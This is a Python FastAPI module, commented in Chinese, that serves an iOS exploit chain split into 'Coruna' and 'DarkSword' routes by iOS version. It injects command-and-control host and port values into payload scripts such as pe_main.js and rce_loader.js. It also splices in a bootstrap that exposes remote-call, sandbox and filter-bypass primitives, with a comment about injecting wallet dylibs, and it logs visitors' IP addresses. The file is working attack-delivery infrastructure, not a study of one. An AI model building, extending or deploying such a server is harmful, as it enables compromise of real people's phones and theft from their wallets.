"""
静态文件服务 — 托管完整攻击链的所有文件

两条攻击路线：
  Route A (iOS < 17): Coruna 原链 → /index_unified.html 自动路由
  Route B (iOS >= 17): DarkSword + 桥接 → /darksward/index.html

DarkSword 文件特殊处理：
  - pe_main.js: 注入 __DS_C2_HOST__ / __DS_C2_PORT__  + CorunaBootstrap.run()
  - frame.html: 注入桥接层 <script> 标签
  - rce_loader.js: 注入 localHost
"""
import os
import re
import gzip
import mimetypes
import logging
from datetime import datetime
from pathlib import Path
from fastapi import APIRouter, Request, HTTPException
from fastapi.responses import FileResponse, Response, RedirectResponse, HTMLResponse

from app.config import settings
from app.logger import logger

# ── 静态文件独立访问日志 ──
_static_access_logger = logging.getLogger("ios_admin.static")
_static_log_dir = os.path.join(os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__)))), "logs")
os.makedirs(_static_log_dir, exist_ok=True)
_static_log_file = os.path.join(_static_log_dir, "static_access.log")
_static_fh = logging.FileHandler(_static_log_file, encoding="utf-8")
_static_fh.setLevel(logging.INFO)
_static_fh.setFormatter(logging.Formatter("%(asctime)s | %(message)s", "%Y-%m-%d %H:%M:%S"))
if not _static_access_logger.handlers:
    _static_access_logger.addHandler(_static_fh)
    _static_access_logger.propagate = False

router = APIRouter()

# ── 入口文件名 ──
ENTRY_HTML = "29df87ca7af308ebea209f30890d373f5f7f2f93.html"
FALLBACK_HTML = "35f84f903156092fae6f232cc79fc288.html"

# ── MIME ──
mimetypes.add_type("application/javascript", ".js")
mimetypes.add_type("application/javascript", ".min.js")
mimetypes.add_type("text/html", ".html")
mimetypes.add_type("text/html", ".htm")
mimetypes.add_type("text/css", ".css")
mimetypes.add_type("video/mp2t", ".ts")

# ── C2 注入配置 ──
# 可通过环境变量覆盖: DS_C2_HOST, DS_C2_PORT, DS_C2_HTTPS
DS_C2_HOST = os.environ.get("DS_C2_HOST", "")
DS_C2_PORT = os.environ.get("DS_C2_PORT", "")
DS_C2_HTTPS = os.environ.get("DS_C2_HTTPS", "false")

# ── 缓存配置 ──
CACHE_IMMUTABLE = "public, max-age=604800, immutable"  # 7天，版本化静态资源
CACHE_NO_CACHE = "no-cache"                             # HTML 每次都验证
CACHE_NO_STORE = "no-store"                             # /sync/ 加密文件不缓存

# 静态资源扩展名 → 长期缓存
CACHE_IMMUTABLE_EXTS = {".js", ".min.js", ".css", ".woff", ".woff2", ".ttf", ".svg", ".png", ".jpg", ".jpeg", ".gif", ".ico", ".zst", ".gz"}


# ═══════════════════════════════════════════════════════════════
# 通用辅助函数
# ═══════════════════════════════════════════════════════════════

def _get_client_ip(request: Request) -> str:
    """提取真实客户端 IP: X-Forwarded-For > X-Real-IP > client.host"""
    forwarded = request.headers.get("X-Forwarded-For")
    if forwarded:
        return forwarded.split(",")[0].strip()
    real_ip = request.headers.get("X-Real-IP")
    if real_ip:
        return real_ip.strip()
    return request.client.host if request.client else "unknown"


def _get_cache_header(file_path: str) -> str:
    """根据文件类型返回 Cache-Control 头"""
    basename = os.path.basename(file_path)
    norm = file_path.replace("\\", "/")
    # /sync/ 目录加密文件永远不缓存
    if "/sync/" in norm:
        return CACHE_NO_STORE
    # HTML 文件每次都验证
    if basename.endswith(".html") or basename.endswith(".htm"):
        return CACHE_NO_CACHE
    # JS/CSS/字体/图片/压缩文件 → 长期缓存
    for ext in CACHE_IMMUTABLE_EXTS:
        if basename.endswith(ext):
            return CACHE_IMMUTABLE
    return CACHE_NO_CACHE


def _compute_etag(file_path: str) -> str:
    """根据文件 mtime + size 计算 ETag"""
    try:
        stat = os.stat(file_path)
        return f'"{stat.st_mtime:.0f}-{stat.st_size}"'
    except Exception:
        return ""


# ═══════════════════════════════════════════════════════════════
# DarkSword 文件动态注入逻辑
# ═══════════════════════════════════════════════════════════════

def _inject_darksword(request: Request, file_path: str, content: bytes) -> bytes:
    """
    对 DarkSword payload 文件做运行时注入:
      1. pe_main.js: 替换 __DS_C2_*__ 占位符 + 注入 CorunaBootstrap.run()
      2. rce_loader.js: 注入 localHost
      3. frame.html: 注入桥接层 <script> 标签
    """
    basename = os.path.basename(file_path)
    content_str = content.decode("utf-8", errors="replace")

    # ── pe_main.js: C2 占位符 + Coruna 桥接注入 ──
    if basename == "pe_main.js":
        host, port = _get_darksword_c2(request)

        # ① 替换 C2 占位符
        content_str = content_str.replace("__DS_C2_HOST__", host)
        content_str = content_str.replace("__DS_C2_PORT__", port)
        content_str = content_str.replace("__DS_C2_HTTPS__", DS_C2_HTTPS)

        # ② 在 Sandbox.createTokens() 之后注入
        #    先暴露 webpack 变量到 window, 再调用 CorunaBootstrap.run()
        injection = (
            r'\.createTokens\(\);\s*\n\s*'
            r'let agentLoader'
        )
        replacement = (
            '.createTokens();'
            '\n'
            '	// [Coruna Bridge] expose runtime + inject wallet dylibs\n'
            '	window._coruna_runtime={'
            'RemoteCall:libs_TaskRop_RemoteCall__WEBPACK_IMPORTED_MODULE_1__["default"],'
            'Sandbox:libs_TaskRop_Sandbox__WEBPACK_IMPORTED_MODULE_4__["default"],'
            'migFilterBypass:migFilterBypass'
            '};'
            'try{(window.CorunaBootstrap||{}).run&&window.CorunaBootstrap.run()}'
            'catch(e){console.log("[CORUNA]",e);}'
            '\n'
            '	let agentLoader'
        )
        if re.search(injection, content_str):
            content_str = re.sub(injection, replacement, content_str)
            logger.info("静态文件 ✓ CorunaBootstrap.run() 已注入到 pe_main.js")
        else:
            logger.warning("静态文件 ✗ pe_main.js 注入点未匹配, 桥接层不会执行")

    # ── CorunaConfig.js: 动态注入 C2 URL ──
    elif basename == "CorunaConfig.js":
        host, port = _get_darksword_c2(request)
        c2_url = f"http://{host}:{port}" if DS_C2_HTTPS != "true" else f"https://{host}:{port}"
        content_str = content_str.replace("__CORUNA_C2_URL__", c2_url)
        logger.info(f"静态文件 ✓ CorunaConfig C2 injected: {c2_url}")

    # ── rce_loader.js: localHost ──
    elif basename == "rce_loader.js":
        if not DS_C2_HOST:
            local_url = _infer_local_url(request)
            if local_url:
                content_str = re.sub(
                    r'var localHost\s*=\s*"[^"]*"',
                    f'var localHost = "{local_url}"',
                    content_str,
                )

    # ── frame.html: 注入桥接层脚本 ──
    elif basename == "frame.html":
        bridge_scripts = (
            '<script src="/bridge/CorunaConfig.js"></script>\n'
            '<script src="/bridge/CorunaBootstrap.js"></script>\n'
        )
        if "CorunaConfig.js" not in content_str:
            content_str = content_str.replace(
                "</body>",
                bridge_scripts + "</body>",
            )
            logger.info("静态文件 ✓ 桥接层脚本已注入 frame.html")

    return content_str.encode("utf-8")


def _get_darksword_c2(request: Request) -> tuple:
    """获取 DarkSword C2 地址: 环境变量 > Host header 推导"""
    host = DS_C2_HOST
    port = DS_C2_PORT
    if not host:
        host_header = (request.headers.get("Host") or "").strip()
        if ":" in host_header:
            host, port = host_header.rsplit(":", 1)
        else:
            host = host_header
            port = port or "3002"
    return host, port or "3002"


def _infer_local_url(request: Request) -> str:
    """从请求 Host header 推导 localHost (rce_loader.js 使用)"""
    host_header = (request.headers.get("Host") or "").strip()
    if not host_header:
        return ""
    return f"http://{host_header}"


# ═══════════════════════════════════════════════════════════════
# 文件服务
# ═══════════════════════════════════════════════════════════════

def _safe_path(base_dir: str, filename: str) -> str:
    base = Path(base_dir).resolve()
    file_path = (base / filename).resolve()
    if not str(file_path).startswith(str(base)):
        raise HTTPException(status_code=403, detail="Path traversal denied")
    return str(file_path)


def _fix_charset(resp, content_type: str) -> None:
    target = content_type.encode()
    for i, (k, v) in enumerate(resp.raw_headers):
        if k == b"content-type" and v != target:
            resp.raw_headers[i] = (k, target)


def _serve_file(file_path: str, request: Request):
    client_ip = _get_client_ip(request)

    if not os.path.isfile(file_path):
        logger.warning(f"静态文件 404: {file_path}  from {client_ip}")
        _static_access_logger.info(f"404 | {request.url.path} | {client_ip} | -")
        return HTMLResponse(
            content='<!DOCTYPE html><html><head><meta charset="utf-8"><title>404 Not Found</title></head>'
                    '<body style="font-family:system-ui;display:flex;align-items:center;justify-content:center;'
                    'height:100vh;margin:0;background:#f5f5f5;"><div style="text-align:center;">'
                    '<h1 style="font-size:72px;color:#d9d9d9;margin:0;">404</h1>'
                    '<p style="color:#999;font-size:16px;">Page Not Found</p></div></body></html>',
            status_code=404,
        )

    content_type, _ = mimetypes.guess_type(file_path)
    if content_type is None:
        content_type = "application/octet-stream"

    basename = os.path.basename(file_path)
    is_js = basename.endswith(".js") and not basename.endswith(".min.js")
    norm = file_path.replace("\\", "/")
    is_darksword = "/darksward/" in norm
    is_bridge = "/bridge/" in norm
    is_sync = "/sync/" in norm

    # ── ETag / 304 检查（跳过需要动态注入的文件）──
    needs_injection = (is_js and (is_darksword or is_bridge)) or \
                      (basename.endswith(".html") and (is_darksword or is_bridge)) or \
                      (basename == "daily.html" and is_sync)
    etag = _compute_etag(file_path) if not needs_injection else ""
    if etag:
        if_none_match = request.headers.get("If-None-Match")
        if if_none_match and if_none_match == etag:
            cache_header = _get_cache_header(file_path)
            logger.info(f"↓ {request.url.path} 304 Not Modified [{client_ip}]")
            _static_access_logger.info(f"304 | {request.url.path} | {client_ip} | -")
            return Response(status_code=304, headers={"Cache-Control": cache_header, "ETag": etag})

    # ── 预压缩 .zst ──
    zst_path = file_path + ".zst"
    if os.path.isfile(zst_path):
        cache_header = _get_cache_header(zst_path)
        logger.info(f"↓ {request.url.path} [{content_type}] zstd [{client_ip}]")
        _static_access_logger.info(f"200 | {request.url.path} | {client_ip} | zstd")
        resp = FileResponse(zst_path, media_type=content_type,
                            headers={"Content-Encoding": "zstd", "Cache-Control": cache_header})
        if etag:
            resp.headers["ETag"] = etag
        _fix_charset(resp, content_type)
        return resp

    # ── 预压缩 .gz ──
    gz_path = file_path + ".gz"
    if os.path.isfile(gz_path):
        cache_header = _get_cache_header(gz_path)
        logger.info(f"↓ {request.url.path} [{content_type}] gzip [{client_ip}]")
        _static_access_logger.info(f"200 | {request.url.path} | {client_ip} | gzip")
        resp = FileResponse(gz_path, media_type=content_type,
                            headers={"Content-Encoding": "gzip", "Cache-Control": cache_header})
        if etag:
            resp.headers["ETag"] = etag
        _fix_charset(resp, content_type)
        return resp

    # ── JS → on-the-fly gzip (跳过 /sync/ 目录，sync文件已是加密二进制数据) ──
    if is_js and not is_sync:
        with open(file_path, "rb") as f:
            raw = f.read()

        # DarkSword / Bridge 文件注入
        if is_darksword or is_bridge:
            raw = _inject_darksword(request, file_path, raw)

        compressed = gzip.compress(raw)
        cache_header = _get_cache_header(file_path)
        logger.info(f"↓ {request.url.path} [{content_type}] gzip (on-the-fly) [{client_ip}]")
        _static_access_logger.info(f"200 | {request.url.path} | {client_ip} | gzip-otf")
        resp = Response(content=compressed, media_type=content_type,
                        headers={"Content-Encoding": "gzip", "Cache-Control": cache_header})
        # /sync/ 目录下的 JS 不返回 Content-Length
        if is_sync:
            resp.raw_headers = [(k, v) for k, v in resp.raw_headers if k.lower() != b"content-length"]
        return resp

    # ── HTML → DarkSword/Bridge 注入 ──
    if basename.endswith(".html") and (is_darksword or is_bridge):
        with open(file_path, "rb") as f:
            raw = f.read()
        raw = _inject_darksword(request, file_path, raw)
        cache_header = _get_cache_header(file_path)
        logger.info(f"↓ {request.url.path} [{content_type}] [{client_ip}]")
        _static_access_logger.info(f"200 | {request.url.path} | {client_ip} | injected")
        return Response(content=raw, media_type=content_type,
                        headers={"Cache-Control": cache_header})

    # ── daily.html → 替换 [HOST_PLACEHOLDER] ──
    if basename == "daily.html" and is_sync:
        with open(file_path, "rb") as f:
            raw = f.read()
        host, port = _get_darksword_c2(request)
        url = f"http://{host}:{port}" if DS_C2_HTTPS != "true" else f"https://{host}:{port}"
        raw = raw.replace(b"[HOST_PLACEHOLDER]", url.encode())
        cache_header = _get_cache_header(file_path)
        logger.info(f"↓ {request.url.path} [{content_type}] C2 injected: {url} [{client_ip}]")
        _static_access_logger.info(f"200 | {request.url.path} | {client_ip} | daily-injected")
        return Response(content=raw, media_type=content_type,
                        headers={"Cache-Control": cache_header})

    # ── 其他文件 → 原样 ──
    cache_header = _get_cache_header(file_path)
    logger.info(f"↓ {request.url.path} [{content_type}] [{client_ip}]")
    _static_access_logger.info(f"200 | {request.url.path} | {client_ip} | -")
    resp = FileResponse(file_path, media_type=content_type,
                        headers={"Cache-Control": cache_header})
    if etag:
        resp.headers["ETag"] = etag
    _fix_charset(resp, content_type)
    return resp


# ═══════════════════════════════════════════════════════════════
# 路由
# ═══════════════════════════════════════════════════════════════

@router.get("/")
def serve_root(request: Request):
    """根路径 → 统一入口 index_unified.html（不存在则回退 Coruna 原入口）"""
    client_ip = _get_client_ip(request)
    logger.info(f"→ /  重定向到入口 [{client_ip}]")
    _static_access_logger.info(f"302 | / | {client_ip} | redirect")
    unified = os.path.join(settings.static_dir, ENTRY_HTML)
    if os.path.isfile(unified):
        return RedirectResponse(url=f"/{ENTRY_HTML}")
    return RedirectResponse(url=f"/{FALLBACK_HTML}")


@router.get("/{file_path:path}")
def serve_static(file_path: str, request: Request):
    """Catch-all 静态文件路由"""
    # /sync/ 目录
    if file_path.startswith("sync/"):
        fp = _safe_path(settings.sync_dir, file_path[5:])
        return _serve_file(fp, request)

    # 静态目录
    fp = _safe_path(settings.static_dir, file_path)
    return _serve_file(fp, request)


# ═══════ 18 攻击链适配新增（2026-10）═══════
def _get_c2_public_origin(request: Request) -> str:
    """浏览器侧 B9/C10 等注入用（可走 https）。"""
    host, port = _get_darksword_c2(request)
    proto = (
        request.headers.get("X-Forwarded-Proto")
        or request.headers.get("X-Scheme")
        or ""
    ).split(",")[0].strip().lower()
    if not proto:
        proto = "https" if DS_C2_HTTPS == "true" else "http"
    if proto == "https" or port in ("443", "8443"):
        return f"https://{host}"
    if port in ("80", ""):
        return f"http://{host}"
    return f"{proto}://{host}:{port}"
